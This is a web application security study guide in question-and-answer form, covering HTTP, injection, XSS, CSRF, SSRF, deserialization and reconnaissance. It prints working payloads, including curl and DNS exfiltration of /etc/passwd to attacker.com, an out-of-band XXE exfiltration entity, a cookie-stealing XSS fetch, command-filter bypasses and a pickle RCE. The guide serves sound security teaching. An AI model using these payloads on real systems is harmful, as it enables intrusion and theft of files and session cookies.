# 🌐 PART 4 — WEB APPLICATION SECURITY

---

## SECTION 1: WEB FOUNDATIONS

### How Does the Web Work?

The web operates on a **client-server model** where a client (typically a web browser) sends requests to a server, which processes them and responds with data.

**Example Request Flow:**
1. User types `https://example.com/login` in browser
2. Browser sends HTTP request to example.com server
3. Server processes request
4. Server responds with HTML page
5. Browser renders the HTML

---

### What Is the Difference Between HTTP and HTTPS?

| Protocol | Full Name                        | Encryption | Security Level |
|----------|----------------------------------|-----------|-----------------|
| **HTTP** | HyperText Transfer Protocol      | None      | Unsafe for sensitive data |
| **HTTPS** | HTTP Secure (uses Transport Layer Security) | Yes (TLS) | Recommended for all sites |

**Key Difference:** HTTPS encrypts all data in transit, preventing interception.

---

### What Is a Representational State Transfer (REST) API?

**REST (Representational State Transfer)** is an architectural style for web services that uses standard Hypertext Transfer Protocol (HTTP) methods to communicate over the web.

**Standard HTTP Methods:**

| Method | Purpose               | Idempotent | Cacheable |
|--------|----------------------|-----------|-----------|
| **GET** | Retrieve data        | Yes       | Yes       |
| **POST** | Submit data          | No        | No        |
| **PUT** | Update/create data   | Yes       | No        |
| **DELETE** | Remove data        | Yes       | No        |
| **HEAD** | Get headers only     | Yes       | Yes       |
| **OPTIONS** | List allowed methods | Yes       | Yes       |
| **PATCH** | Partial update       | No        | No        |

**Example RESTful API Calls:**

```
GET /api/users/5         → Retrieve user with ID 5
POST /api/users          → Create new user
PUT /api/users/5         → Update user 5
DELETE /api/users/5      → Delete user 5
```

---

### What Is an HTTP Request?

An **HTTP request** is a message sent from a client to a server asking for a resource or action.

**HTTP Request Structure:**

```http
GET /path/to/resource HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0
Accept: text/html
Cookie: session=abc123
Authorization: Bearer token123
X-Forwarded-For: 1.2.3.4
```

**Common Request Headers:**

| Header | Purpose | Example |
|--------|---------|---------|
| **Host** | Domain being requested (required in HTTP/1.1) | example.com |
| **User-Agent** | Client identification | Mozilla/5.0 |
| **Referer** | Previous page the user came from | https://google.com |
| **Cookie** | Session and authentication data | session=abc123 |
| **Authorization** | Authentication credentials | Bearer token123 |
| **X-Forwarded-For** | Original client IP (behind proxy) | 1.2.3.4 |

---

### What Is an HTTP Response?

An **HTTP response** is the server's message back to the client containing the requested resource or error information.

**HTTP Response Structure:**

```http
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 1234
Set-Cookie: session=abc123; HttpOnly; Secure
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Cache-Control: no-cache

<html>...</html>
```

**Common Response Headers:**

| Header | Purpose | Example |
|--------|---------|---------|
| **Set-Cookie** | Store data in client browser | session=abc123 |
| **Content-Type** | Data format being sent | text/html, application/json |
| **Content-Length** | Size of response body | 1234 |
| **Cache-Control** | Caching instructions | max-age=3600 |
| **Location** | Redirect destination | /login |
| **X-Frame-Options** | Clickjacking protection | DENY |
| **X-Content-Type-Options** | MIME type enforcement | nosniff |
| **Strict-Transport-Security** | Force HTTPS | max-age=31536000 |

---

## SECTION 2: WEB SECURITY FUNDAMENTALS

### What Is the Difference Between Authentication and Authorization?

| Concept | Definition | Example |
|---------|-----------|---------|
| **Authentication** | Verifying who you are | Login with username/password |
| **Authorization** | What you're allowed to do | Admin access vs user access |

**Example Scenario:**
- **Authentication:** System verifies you are John Smith
- **Authorization:** System allows John Smith to view reports but not delete users

---

### What Is Session Management?

**Session management** is the process of tracking a user's authenticated state after they log in.

**Common Session Mechanisms:**

| Mechanism | How It Works | Security Considerations |
|-----------|------------|------------------------|
| **Cookies** | Browser stores session ID; sent with each request | Must have HttpOnly, Secure, SameSite flags |
| **Session IDs** | Server maintains session state | Must be random and unpredictable |
| **JSON Web Tokens (JWT)** | Stateless token containing claims | Verify signature; watch for token expiration |

---

### What Are Cookies?

**Cookies** are small pieces of data stored on the client side and automatically sent with every request to the server.

**Security Flags for Cookies:**

| Flag | Purpose | Example |
|------|---------|---------|
| **HttpOnly** | Prevents JavaScript access; only sent over HTTP(S) | Protects from XSS cookie theft |
| **Secure** | Only sent over HTTPS, not HTTP | Prevents interception on unencrypted connections |
| **SameSite** | Controls when cookies sent cross-site | Strict, Lax, or None; prevents CSRF |
| **Domain** | Which domains can access the cookie | domain=example.com |
| **Path** | Which paths can access the cookie | path=/admin |
| **Expires/Max-Age** | When the cookie expires | Expires=Wed, 01 Jan 2025 00:00:00 GMT |

**Example Secure Cookie:**

```
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict; Max-Age=3600
```

---

### What Is the Same-Origin Policy (SOP)?

**Same-Origin Policy** is a browser security feature that prevents JavaScript from one origin accessing data from another origin.

**What Constitutes the Same Origin?**

```
https://example.com/page1  vs  https://example.com/page2       ✓ Same origin
https://example.com        vs  http://example.com              ✗ Different protocol
https://example.com        vs  https://api.example.com         ✗ Different subdomain
https://example.com        vs  https://example.com:8080        ✗ Different port
```

**Why It Matters:** Prevents malicious sites from stealing data from your bank's website.

---

### What Is Cross-Origin Resource Sharing (CORS)?

**CORS (Cross-Origin Resource Sharing)** is a mechanism allowing servers to specify which origins can access their resources.

**CORS Headers:**

| Header | Purpose |
|--------|---------|
| **Access-Control-Allow-Origin** | Which origins can access (example: `*` or `https://trusted.com`) |
| **Access-Control-Allow-Methods** | Which HTTP methods allowed (GET, POST, etc.) |
| **Access-Control-Allow-Headers** | Which custom headers allowed |
| **Access-Control-Allow-Credentials** | Whether credentials (cookies) are allowed |
| **Access-Control-Max-Age** | How long preflight results are cached |

**CORS Preflight Request:**

When making certain requests (like DELETE or custom headers), the browser first sends an OPTIONS request to ask permission:

```http
OPTIONS /api/users HTTP/1.1
Origin: https://frontend.com
Access-Control-Request-Method: DELETE
```

**Vulnerable CORS Configuration:**

```
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
```

This is dangerous because `*` means any origin, but credentials should only go to trusted origins.

---

### What Is Content Security Policy (CSP)?

**CSP (Content Security Policy)** is an HTTP header that restricts where resources (scripts, images, styles) can be loaded from.

**Example CSP Header:**

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.com; img-src *
```

**Meaning:**
- Default: Load from same origin only
- Scripts: Load from same origin or trusted.com
- Images: Load from anywhere

**CSP Bypass Techniques:**

1. Find allowed domain with JSONP endpoint
2. Upload JavaScript file if uploads allowed
3. Exploit if `unsafe-inline` or `unsafe-eval` present
4. Use whitelisted CDN that allows user uploads

---

### What Are Security Headers?

**Security Headers** are HTTP response headers that instruct browsers on security policies.

| Header | Purpose | Example |
|--------|---------|---------|
| **X-Frame-Options** | Prevent clickjacking; prevent page being framed | DENY, SAMEORIGIN |
| **X-Content-Type-Options** | Prevent MIME type sniffing | nosniff |
| **Strict-Transport-Security (HSTS)** | Force HTTPS for all connections | max-age=31536000; includeSubDomains |
| **X-XSS-Protection** | Enable browser XSS filter (legacy) | 1; mode=block |

---

## SECTION 3: INJECTION ATTACKS

### What Is SQL Injection (SQLi)?

**SQL Injection** is an attack where malicious Structured Query Language (SQL) code is inserted into input fields, allowing attackers to manipulate database queries.

**How SQL Injection Works:**

```sql
-- Vulnerable application code:
query = "SELECT * FROM users WHERE username = '" + userInput + "'"

-- Normal input:
userInput = "admin"
-- Results in: SELECT * FROM users WHERE username = 'admin'

-- Malicious input (SQL Injection):
userInput = "admin' OR '1'='1"
-- Results in: SELECT * FROM users WHERE username = 'admin' OR '1'='1'
-- '1'='1' is always true, so ALL users are returned
```

**Common SQL Injection Payloads:**

| Attack Type | Payload | Purpose |
|------------|---------|---------|
| **Authentication Bypass** | `admin' --` | Bypasses password check |
| **Authentication Bypass** | `' OR '1'='1` | Returns all users |
| **Union-Based** | `' UNION SELECT null,database(),version()--` | Extract database info |
| **Blind (Boolean)** | `' AND 1=1--` | True condition; `' AND 1=2--` for false |
| **Blind (Time-Based)** | `' AND SLEEP(5)--` | Detects condition based on response time |
| **Error-Based** | `' AND extractvalue(1,concat(0x7e,database()))--` | Extract data via error messages |

**Second-Order SQL Injection:**

```
1. User registers with username: admin'--
2. Username stored in database (escaped on insert)
3. Later: Password reset function queries: 
   UPDATE users SET password = 'new' WHERE username = 'admin'--'
4. The -- comments out the rest, updating admin's password
```

---

### What Is NoSQL Injection?

**NoSQL Injection** attacks exploit vulnerabilities in NoSQL databases (MongoDB, CouchDB, etc.) by injecting operators instead of SQL.

**MongoDB Injection Examples:**

```javascript
// Authentication bypass
{"username": {"$ne": null}, "password": {"$ne": null}}
// Matches any document where username and password are not null

// Extract data with regex
{"username": "admin", "password": {"$regex": "^a"}}
// Finds admin with password starting with 'a'

// Operator injection
{"username": {"$in": ["admin", "user"]}}
// Matches username admin OR user
```

---

### What Is LDAP Injection?

**LDAP Injection** attacks exploit LDAP (Lightweight Directory Access Protocol) directory services by injecting operators.

```
# Normal authentication filter:
(&(uid=admin)(password=secret))

# Injection - bypass password check:
(&(uid=admin)(password=*))(&))

# Injection - enumerate users:
(&(uid=*)(password=secret))
```

---

### What Is Command Injection?

**Command injection** allows attackers to execute arbitrary operating system commands through vulnerable input parameters.

**Command Separator Characters:**

| Character | Meaning | Example |
|-----------|---------|---------|
| `;` | Statement terminator; execute next command | `ping 8.8.8.8; cat /etc/passwd` |
| `\|` | Pipe; send output to next command | `whoami \| mail attacker@evil.com` |
| `\|\|` | Logical OR; execute if first fails | `invalid_command \|\| id` |
| `&&` | Logical AND; execute if first succeeds | `whoami && pwd` |
| `` ` `` | Command substitution (legacy) | `` `whoami` `` |
| `$()` | Command substitution (modern) | `$(whoami)` |
| `&` | Background execution (Windows) | `cmd1 & cmd2` |
| `\n` | Newline; inject new command | `ping 8.8.8.8\nid` |

**Filter Bypass Techniques:**

| Bypass Type | Example | Purpose |
|------------|---------|---------|
| **Space Removal** | `ls${IFS}-la` | Use Internal Field Separator instead of space |
| **Space Removal** | `ls<>-la` | Use redirection operators instead of space |
| **Space Removal** | `{ls,-la}` | Brace expansion to separate arguments |
| **Character Escaping** | `ca\t /etc/passwd` | Insert tab to evade filtering |
| **Quote Breaking** | `ca''t /etc/passwd` | Break blocked keyword with empty quotes |
| **Wildcard** | `/bin/c?t /etc/passwd` | Use ? to match single character |
| **Wildcard** | `/bin/c* /etc/passwd` | Use * for wildcard matching |
| **Encoding** | `echo Y2F0IC9ldGMvcGFzc3dk \| base64 -d \| bash` | Base64 encode and decode |

**Data Exfiltration via Command Injection:**

```bash
# DNS exfiltration
cat /etc/passwd | xxd -p -c 16 | while read line; do ping -c 1 $line.attacker.com; done

# HTTP exfiltration
curl http://attacker.com/$(cat /etc/passwd | base64 | tr -d '\n')

# Time-based extraction (blind)
if [ $(cat /etc/passwd | cut -c 1) == 'r' ]; then sleep 5; fi
```

---

### What Is XML External Entity (XXE) Injection?

**XXE (XML External Entity)** attacks exploit XML parsers by injecting external entity definitions that can read files or cause Denial of Service (DoS).

**Basic XXE File Read:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<test>&xxe;</test>
```

**XXE Out-of-Band Extraction (Exfiltrate via HTTP):**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
  %eval;
  %exfil;
]>
<test></test>
```

**XXE DoS (Billion Laughs Attack):**

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<lolz>&lol3;</lolz>
```

---

## SECTION 4: AUTHENTICATION & SESSION ATTACKS

### What Are Common Authentication Vulnerabilities?

| Vulnerability | Description | Impact |
|---------------|-------------|--------|
| **Default Credentials** | Admin:admin, root:toor | Immediate unauthorized access |
| **Weak Password Policy** | Allows simple passwords | Brute force attacks succeed |
| **Missing Account Lockout** | No limit on failed attempts | Brute force attacks possible |
| **Session Fixation** | Attacker forces known session ID | Session hijacking |
| **Predictable Tokens** | Session IDs are sequential | Guess valid session IDs |
| **Missing Multi-Factor Authentication** | Only password required | Account takeover via password compromise |
| **Insecure Password Reset** | Predictable or no verification | Unauthorized password resets |

---

### What Is Session Fixation?

**Session fixation** is an attack where an attacker forces a user to use a known session ID.

**Attack Steps:**

1. Attacker obtains valid session: `PHPSESSID=attacker123`
2. Attacker sends victim link: `http://site.com/?PHPSESSID=attacker123`
3. Victim clicks link and logs in with attacker's session ID
4. Attacker uses the same session ID to impersonate victim

---

### What Is Brute Force Attack?

**Brute force attacks** systematically try all possible passwords until the correct one is found.

**Mitigation:**

- Implement account lockout after N failed attempts
- Add delays between attempts
- Use CAPTCHA challenges
- Implement rate limiting

---

### What Is Credential Stuffing?

**Credential stuffing** uses leaked username/password pairs from other breaches to compromise accounts.

**Why Effective:** Many users reuse passwords across sites.

**Mitigation:** Password managers; unique passwords per site; breach monitoring services.

---

## SECTION 5: CROSS-SITE ATTACKS

### What Is Cross-Site Scripting (XSS)?

**Cross-Site Scripting (XSS)** is an injection attack where JavaScript code is injected into web pages and executed in users' browsers.

**Three Types of XSS:**

| Type | Storage | Execution Time | Example |
|------|---------|-----------------|---------|
| **Reflected** | Not stored | Immediate | Parameter: `?name=<script>alert(1)</script>` |
| **Stored** | Persisted in database | Later for all users | Malicious comment saved in database |
| **DOM-Based** | Client-side manipulation | Client-side JavaScript | JavaScript modifies DOM based on user input |

**XSS Payload Examples:**

```javascript
// Basic alerts
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>

// Case variation bypass
<ScRiPt>alert('XSS')</ScRiPt>

// Nested tag bypass
<<script>script>alert('XSS')<</script>/script>

// HTML entity encoding
&#60;script&#62;alert('XSS')&#60;/script&#62;

// Hex encoding
\x3cscript\x3ealert('XSS')\x3c/script\x3e

// DOM XSS via hash
#<img src=x onerror=alert('XSS')>

// Cookie stealing
<script>
  fetch('http://attacker.com/steal?cookie=' + document.cookie)
</script>
```

**Context Matters - Injection Payloads by Location:**

```html
<!-- HTML Context -->
<div>USER_INPUT</div>
Payload: <script>alert(1)</script>

<!-- Attribute Context -->
<div title="USER_INPUT"></div>
Payload: " onmouseover="alert(1)"

<!-- JavaScript Context -->
<script>var x = 'USER_INPUT';</script>
Payload: '; alert(1); //

<!-- URL Context -->
<a href="USER_INPUT">Click</a>
Payload: javascript:alert(1)

<!-- CSS Context -->
<style>body { background: url('USER_INPUT'); }</style>
Payload: '); }</style><script>alert(1)</script>
```

---

### What Is Cross-Site Request Forgery (CSRF)?

**Cross-Site Request Forgery (CSRF)** is an attack that forces an authenticated user to perform unwanted actions on a website where they're logged in.

**Attack Requirements:**

1. Relevant action that changes state (transfer money, change password)
2. Cookie-based authentication (session automatically sent)
3. No unpredictable parameters (no CSRF tokens)

**CSRF Attack Example:**

```html
<!-- Attacker's page -->
<img src="https://bank.com/transfer?from=checking&to=attacker&amount=1000">

<!-- When victim visits this page while logged into bank:
     Browser automatically sends session cookie
     Bank processes transfer unknowingly -->
```

**CSRF Defenses:**

| Defense | How It Works |
|---------|------------|
| **CSRF Token** | Unique, unpredictable token per form; server validates |
| **SameSite Cookie** | Cookie only sent to same origin; not cross-site |
| **Origin/Referer Check** | Server verifies request came from correct origin |

**CSRF Defense Bypass Techniques:**

```javascript
// Change method (GET instead of POST)
// Some servers accept both

// Change Content-Type
// application/x-www-form-urlencoded instead of application/json

// Referer bypass
Referer: https://target.com.attacker.com
Referer: https://target.com@attacker.com
```

---

## SECTION 6: DATA ACCESS & TRAVERSAL ATTACKS

### What Is Insecure Direct Object Reference (IDOR)?

**IDOR (Insecure Direct Object Reference)** is an access control vulnerability where users can access resources by modifying an identifier (ID) in the request.

**Examples:**

```
Normal: /profile?id=123         → Your profile
Attack: /profile?id=124         → Someone else's profile
Normal: /download?file=report1   → Your report
Attack: /download?file=report2   → Different report
```

**IDOR Mass Enumeration:**

```bash
# Loop through IDs to enumerate all data
for i in {1..1000}; do
  curl "https://api.example.com/user/$i" | grep -o "name.*email"
done
```

---

### What Is Directory Traversal?

**Directory traversal** (also called path traversal) allows attackers to access files outside the intended web root directory.

**Directory Traversal Payloads:**

```
../../../../etc/passwd
..\..\..\..\windows\win.ini
..\\..\\..\\windows\\system32
```

**Encoding Bypasses:**

```
%2e%2e%2f = ../
..%252f = ../ (double encoded)
%c0%ae = ../ (Unicode)
```

---

### What Is File Upload Vulnerability?

**File upload vulnerabilities** allow attackers to upload malicious files that execute on the server.

**Attack Types:**

| Attack | Description | Mitigation |
|--------|------------|-----------|
| **Web Shell Upload** | Upload PHP/ASP file for RCE | Validate file type and extension |
| **SVG XSS** | Upload SVG with embedded JavaScript | Disable script execution in uploads |
| **Polyglot File** | Image file containing executable code | Validate file magic bytes (not just extension) |
| **Double Extension** | `file.php.jpg` confuses parser | Validate true file type |
| **Null Byte Injection** | `file.php%00.jpg` truncates extension | Use modern frameworks that handle this |

---

### What Is Remote File Inclusion (RFI)?

**Remote File Inclusion (RFI)** allows attackers to include and execute remote files in an application.

**Example:**

```
?page=http://attacker.com/shell.php
?file=https://attacker.com/payload.txt
```

**Requires:** `allow_url_include` enabled in PHP configuration.

---

### What Is Local File Inclusion (LFI)?

**Local File Inclusion (LFI)** allows attackers to include local files in an application's execution.

**Examples:**

```
?page=../../../../etc/passwd
?file=../../config.php
?include=/var/www/html/../../etc/passwd
```

**PHP Wrappers for LFI:**

| Wrapper | Purpose | Usage |
|---------|---------|-------|
| **php://** | Read PHP input/output streams | `php://input`, `php://filter` |
| **file://** | Access local filesystem | `file:///etc/passwd` |
| **data://** | Embed data inline | `data://text/plain,<?php system($_GET['cmd']); ?>` |
| **filter://** | Apply filters to streams | `php://filter/convert.base64-encode/resource=index.php` |
| **expect://** | Execute system commands | `expect://whoami` |

**Example: Reading Files with PHP Filter:**

```
?page=php://filter/convert.base64-encode/resource=index.php

# Server base64-encodes the file before including it
# Prevents execution; output can be decoded
```

---

## SECTION 7: ADVANCED WEB ATTACKS

### What Is Server-Side Request Forgery (SSRF)?

**Server-Side Request Forgery (SSRF)** tricks the server into making requests to attacker-specified URLs, often targeting internal services.

**SSRF Targets:**

```
Internal IP Ranges: 192.168.0.0/16, 10.0.0.0/8, 172.16.0.0/12
Cloud Metadata: http://169.254.169.254/latest/meta-data/ (AWS)
Localhost: http://127.0.0.1:8080/admin
```

**SSRF Bypass Techniques:**

```
Decimal IP:        http://2130706433/  (127.0.0.1 in decimal)
Hexadecimal IP:    http://0x7f.0.0.1/
Domain Confusion:  http://localhost@attacker.com (@ redirect)
Fragment Bypass:   http://attacker.com#@localhost
Null Byte:         http://attacker.com%00/localhost
```

**Blind SSRF Detection (No Response Visible):**

```
DNS Pingback: http://unique.burpcollaborator.net
Time Delay: http://slowserver.com
Error Differences: Compare responses for valid vs invalid targets
```

---

### What Is Server-Side Template Injection (SSTI)?

**SSTI (Server-Side Template Injection)** exploits template engines by injecting code that gets executed server-side.

**Template Injection Detection:**

```
{{7*7}}        → 49  = Vulnerable (Jinja2, Twig)
${7*7}         → 49  = Vulnerable (Freemarker, JSP)
<%= 7*7 %>     → 49  = Vulnerable (ERB - Ruby)
${{7*7}}       → 49  = Vulnerable (Velocity)

If output is {{7*7}}, it's not vulnerable (just echoed)
```

**Jinja2 SSTI Exploitation:**

```javascript
{{config.items()}}  // List config

{{''.__class__.__mro__[2].__subclasses__()}}  // Get subclasses

{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}  // Read file
```

---

### What Is Race Condition in Web Applications?

**Race conditions** occur when application logic depends on timing, allowing attackers to exploit the window between checks and execution.

**Common Targets:**

| Target | Attack |
|--------|--------|
| **Coupon Redemption** | Redeem same coupon twice simultaneously |
| **Money Transfer** | Transfer same balance to multiple accounts |
| **Account Creation** | Create duplicate accounts |
| **Vote Counting** | Vote multiple times simultaneously |
| **File Processing** | Upload + process before validation |

**Race Condition Exploitation:**

```python
import threading
import requests

def make_request():
    requests.post('/transfer', data={'amount': 100})

# Create 50 threads to send requests simultaneously
threads = [threading.Thread(target=make_request) for _ in range(50)]
for t in threads:
    t.start()
```

---

### What Is HTTP Request Smuggling?

**HTTP Request Smuggling** exploits differences in how proxies and servers parse HTTP requests to bypass security controls.

**CL.TE Attack (Content-Length then Transfer-Encoding):**

```http
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**TE.CL Attack (Transfer-Encoding then Content-Length):**

```http
POST / HTTP/1.1
Host: vulnerable.com
Transfer-Encoding: chunked
Content-Length: 3

8
SMUGGLED
0
```

---

### What Is CR-LF Injection?

**CR-LF (Carriage Return Line Feed) Injection** exploits improper handling of line breaks in protocols.

**HTTP Protocol Example:**

```
Parameter: mail
Payload: /mail%0D%0AHELO test.com%0D%0A
```

**HTTPS/TLS SNI Spoofing:**

```
# Hex 20 for empty character instead of /
# Smuggling SMTP over TLS via SNI change
```

---

### What Is Web Cache Poisoning?

**Web Cache Poisoning** tricks a cache into storing malicious content that gets served to other users.

**Example:**

```http
GET / HTTP/1.1
Host: vulnerable.com
X-Forwarded-Host: attacker.com

# If cached, all subsequent users receive attacker's response
```

---

### What Is HTTP Parameter Pollution (HPP)?

**HTTP Parameter Pollution (HPP)** exploits differences in how servers handle duplicate parameters.

**Server Behavior Differences:**

```
PHP/Apache: Last value used
?param=1&param=2  → param=2

ASP.NET/IIS: Concatenated
?param=1&param=2  → param=1,2

Tomcat: First value used
?param=1&param=2  → param=1
```

---

### What Is Prototype Pollution?

**Prototype pollution** modifies JavaScript object prototypes, affecting all objects in an application.

**Impact:**

- Bypass authentication
- Execute arbitrary functions
- Modify application behavior

---

### What Is Insecure Deserialization?

**Insecure Deserialization** exploits unsafe deserialization of untrusted data, allowing arbitrary code execution.

**Attack Examples:**

```python
# Python pickle
import pickle, os
class RCE:
    def __reduce__(self):
        return (os.system, ('whoami',))
payload = pickle.dumps(RCE())

# Java deserialization
java -jar ysoserial.jar CommonsCollections1 'whoami' > payload.ser

# PHP object injection
O:8:"Example":1:{s:4:"cmd";s:6:"whoami";}
```

---

### What Is GraphQL Vulnerability?

**GraphQL** vulnerabilities often expose excessive amounts of data due to introspection and lack of proper access controls.

**Common Issues:**

| Vulnerability | Description |
|---------------|-------------|
| **Introspection Enabled** | Attackers can query schema and discover available fields |
| **Excessive Data Exposure** | Returns full object graphs without authorization checks |
| **No Rate Limiting** | Queries can be batched to enumerate data |
| **Alias Attack** | Use aliases to bypass rate limits |
| **Depth Limiting Bypass** | Deeply nested queries cause DoS |

---

### What Is Session Puzzling?

**Session puzzling** (session variable overloading) occurs when an application uses the same session variable for different purposes in different contexts.

**Attack Example:**

```
1. Session variable "level" = "user"
2. Admin function sets "level" = "admin" in session
3. If not properly cleared, regular user retains "admin" level
4. Or attacker manipulates session across different flows
```

---

### What Are Detailed WebSocket Security Issues?

**WebSocket** vulnerabilities go beyond basic attacks:

**Security Issues:**

| Issue | Description |
|-------|-------------|
| **No Origin Validation** | Accepts connections from any origin |
| **Missing CSRF Protection** | No token validation on upgrade |
| **Authentication Bypass** | No auth check before accepting socket |
| **Input Validation** | No sanitization of WebSocket messages |
| **Cross-Site WebSocket Hijacking** | Steal socket connection from other user |

**Testing WebSockets:**

```javascript
// Browser console
var ws = new WebSocket('wss://target.com/ws');
ws.onmessage = function(e) { console.log(e.data); }
ws.send('{"test":"data"}');
```

---

### What Are Subdomain Takeover Attacks?

**Subdomain takeover** occurs when a subdomain points to an unclaimed resource, allowing attackers to control it.

**Vulnerable Services:**

- GitHub Pages
- Heroku
- Amazon S3
- Microsoft Azure
- Shopify
- Fastly

**Detection:**

```bash
# Find subdomain CNAME
dig CNAME sub.target.com

# Check if resource is unclaimed
# If NXDOMAIN or specific error → likely vulnerable
```

---

### What Is Clickjacking?

**Clickjacking** tricks users into clicking on hidden elements by overlaying transparent pages.

**Protection:** `X-Frame-Options: DENY` header prevents framing.

---

### What Are Business Logic Flaws?

**Business logic flaws** exploit legitimate application workflows for unauthorized benefits.

| Flaw | Example |
|------|---------|
| **Negative Price** | Purchase with `-$100` refund |
| **Integer Overflow** | Quantity `999999999` for pricing bypass |
| **Skipped Steps** | Skip payment in purchase flow |
| **Time Window Abuse** | Exploit race condition in workflow |

---

## SECTION 8: WEB FINGERPRINTING & RECONNAISSANCE

### What Is Banner Grabbing?

**Banner grabbing** identifies server software and versions via HTTP headers.

**Example:**

```http
Server: Apache/2.4.41
X-Powered-By: PHP/7.4.3
```

**Tools:** curl, nmap, Burp Suite

---

### What Is Web Application Fingerprinting?

**Web fingerprinting** identifies technologies used in a web application.

**Tools & Techniques:**

| Tool | Purpose |
|------|---------|
| **WhatWeb** | Fingerprinting via HTTP fingerprints |
| **Wappalyzer** | Browser extension detecting tech stacks |
| **BuiltWith** | Online fingerprinting service |
| **retire.js** | Identifies vulnerable JavaScript libraries |
| **npm audit** | Detects vulnerable Node.js packages |

---

### What Is DNS Reconnaissance?

**DNS reconnaissance** discovers infrastructure by analyzing DNS records.

**DNS Record Types:**

| Record | Purpose |
|--------|---------|
| **A** | IPv4 address |
| **AAAA** | IPv6 address |
| **CNAME** | Canonical name (alias) |
| **MX** | Mail exchanger |
| **NS** | Name server |
| **TXT** | Text data (SPF, DKIM) |
| **SOA** | Start of Authority |
| **PTR** | Reverse DNS |
| **SRV** | Service record |

**DNS Security:**

| Standard | Purpose |
|----------|---------|
| **DNSSEC** | Cryptographic signing of DNS responses |
| **DNS over HTTPS (DoH)** | Encrypted DNS queries |
| **DNS over TLS (DoT)** | Encrypted DNS queries |
| **SPF** | Sender Policy Framework; prevents email spoofing |
| **DKIM** | DomainKeys Identified Mail; authenticates emails |
| **DMARC** | Domain-based Message Authentication |

---

### What Is Hidden Infrastructure Discovery?

**Hidden Infrastructure Discovery** identifies backend systems hidden behind proxies/CDNs.

| Method | Description |
|--------|-------------|
| **SSL Certificate Analysis** | Identify backend via certificate data |
| **DNS Records** | Find original IP via DNS history |
| **Host Header Poisoning** | Bypass proxy routing with Host header |
| **Search Engines** | LeakIX, Shodan, Google dorking |

---

## SECTION 9: WEB TESTING TOOLS & TECHNIQUES

### What Is Burp Suite?

**Burp Suite** is the standard web application testing platform for security professionals.

**Key Features:**

| Feature | Purpose |
|---------|---------|
| **Proxy** | Intercept and modify browser requests/responses |
| **Repeater** | Resend modified requests for testing |
| **Intruder** | Automated attack tool with payloads |
| **Comparer** | Compare two requests/responses side-by-side |
| **Decoder** | Encode/decode data (URL, Base64, HTML, etc.) |
| **Scanner** | Automated vulnerability scanning |

---

### What Are Common Web Testing Tools?

| Tool | Purpose |
|------|---------|
| **Gobuster** | Directory brute forcing |
| **FFUF** | Fast web fuzzer; parameter discovery |
| **Dirsearch** | Directory and file discovery |
| **Nikto** | Web server vulnerability scanner |
| **sqlmap** | Automated SQL injection testing |
| **WhatWeb** | Web technology fingerprinting |
| **Wayback Machine** | Historical snapshots of websites |

---

### What Are Security Wordlists?

**Wordlists** contain common passwords, usernames, directories, and parameters for testing.

**High-Quality Wordlists:**

- **Assetnote Wordlists:** Curated from real-world applications and security research
- **SecLists:** Comprehensive collection of security testing lists
- **Custom Wordlists:** Built from findings and reconnaissance

---

### What Is Parameter Fuzzing?

**Parameter fuzzing** tests endpoints with various inputs to discover vulnerable parameters.

**Common Vulnerable Parameters:**

```
?ip=127.0.0.1              # Ping functionality; SSRF
?file=report.pdf           # File operations; LFI/RFI
?url=http://               # URL fetching; SSRF
?host=google.com           # DNS lookup; SSRF
?admin=false               # Privilege escalation
?redirect=http://evil.com  # Open redirect
```

---

## SECTION 10: WEB CONTENT DELIVERY & PERFORMANCE

### What Is a Content Delivery Network (CDN)?

**CDN (Content Delivery Network)** distributes content geographically and provides DDoS protection.

**Security Implications:**

- Hides actual origin server IP
- But can be bypassed via DNS records, SSL certs, or headers
- Adds security layer but not a complete solution

---

### What Are Open Redirects?

**Open redirect** vulnerabilities allow redirecting users to arbitrary external sites.

**Example:**

```
?redirect=http://attacker.com
?return_url=javascript:alert(1)
?next=/admin (application doesn't validate)
```

**Interstitial Pages:**

Warning pages before redirect:
"You are leaving our site and going to: http://example.com"
[Continue] [Cancel]

Users often blindly click through; better to prevent open redirects entirely.

---

## SECTION 11: ADVANCED BROWSER & PROTOCOL ATTACKS

### What Are Bluetooth Low Energy (BLE) Attacks?

While primarily not web, BLE can interact with web applications for authentication/tracking.

**BLE Security Issues:**

- Weak pairing mechanisms
- Lack of encryption
- Device impersonation

---

### What Is Browser-in-the-Browser (BitB) Attack?

**Browser-in-the-Browser** creates fake browser windows mimicking legitimate login popups.

**Purpose:** Steal credentials by making users think they're on a legitimate site.

---

### What Is Prompt Injection?

**Prompt injection** attacks web applications that use AI/LLM by injecting malicious prompts.

**Example:**

```
User Input: "Summarize this: [JAILBREAK PROMPT TO MAKE AI LEAK SYSTEM INFO]"
```

---

### What Is MAC Flooding?

**MAC Flooding** floods a network switch with fake MAC addresses to overflow the Content Addressable Memory (CAM) table.

**Result:** Switch enters failover mode; broadcasts all traffic (network becomes a hub).

---

## SECTION 12: SECURE DEVELOPMENT PRACTICES

### What Are Web Application Security Best Practices?

| Practice | Purpose |
|----------|---------|
| **Input Validation** | Reject malicious input |
| **Output Encoding** | Prevent XSS; encode user data before display |
| **Parameterized Queries** | Prevent SQL injection; separate code from data |
| **Least Privilege DB Accounts** | Limit database account permissions |
| **Security Headers** | Set HTTP headers for browser protections |
| **HTTPS Only** | Encrypt all communications |
| **Rate Limiting** | Prevent brute force and DoS attacks |
